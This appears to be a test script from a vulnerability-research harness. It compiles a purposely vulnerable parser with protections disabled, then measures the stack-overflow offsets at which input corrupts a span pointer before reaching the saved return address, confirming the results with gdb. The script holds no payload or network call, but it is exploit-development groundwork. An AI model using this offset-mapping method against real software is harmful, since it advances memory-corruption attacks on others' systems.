#!/bin/sh
# W369: measure the span object that sits between the overflowing check-output
# copy and the parser's saved RIP. No network, debugger write, shell or command.
set -eu
ROOT=$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)
cd "$ROOT"
mkdir -p evidence
clang++ -std=c++20 -O0 -g -fno-stack-protector -fno-pie -no-pie \
  -DMKEVENT_SOURCE='"../src/vuln/mkevent.cc"' \
  harness/span_driver.cc -o harness/bin/vuln-span-plain

fails=0
run() {
  out=$1; shift
  set +e
  ./harness/bin/vuln-span-plain "$@" > "evidence/$out.out" 2>&1
  echo $? > "evidence/$out.rc"
  set -e
}
check() {
  name=$1; shift
  if "$@"; then echo "PASS $name"; else echo "FAIL $name"; fails=$((fails + 1)); fi
}
# 8290 NUL-free bytes restore the six nonzero low bytes of the canonical span
# data pointer; parse_notification's own terminator writes byte 6 (zero) and
# the copy never touches byte 7. The real parser then returns normally.
run span-preserve-8290 preserve 8290
check span-preserve-8290 sh -c 'test "$(cat evidence/span-preserve-8290.rc)" = 0 && grep -q MESSAGE_SIZE=8334 evidence/span-preserve-8290.out'

# One byte further writes byte 6 as 0x41: non-canonical/unmapped span pointer,
# fault in the return-object construction before the saved RIP is reached.
run span-preserve-8291 preserve 8291
check span-preserve-8291 sh -c 'test "$(cat evidence/span-preserve-8291.rc)" = 139'

# A plain 8383-byte fill reaches the saved RIP slots but corrupts the span
# data pointer to 0x4141414141414141, so the epilogue faults first.
run span-fill-8383 fill 8383 0x41
check span-fill-8383 sh -c 'test "$(cat evidence/span-fill-8383.rc)" = 139'

gdb -q -batch -ex 'set pagination off' -ex run \
  -ex 'printf "rip=%p rbp=%p\n", $rip, $rbp' \
  -ex 'x/2gx $rbp-0x58' -ex 'bt 4' \
  --args ./harness/bin/vuln-span-plain fill 8383 0x41 \
  > evidence/gdb-span-fill-8383.out 2>&1
check gdb-span-fill-8383 sh -c 'grep -q 0x4141414141414141 evidence/gdb-span-fill-8383.out && grep -q parse_notification evidence/gdb-span-fill-8383.out'

if [ "$fails" -eq 0 ]; then
  echo SPAN_EXPERIMENT_OK 4 PASS / 0 FAIL | tee evidence/span-last-run.out
else
  echo SPAN_EXPERIMENT_FAIL "$fails" | tee evidence/span-last-run.out
  exit 1
fi
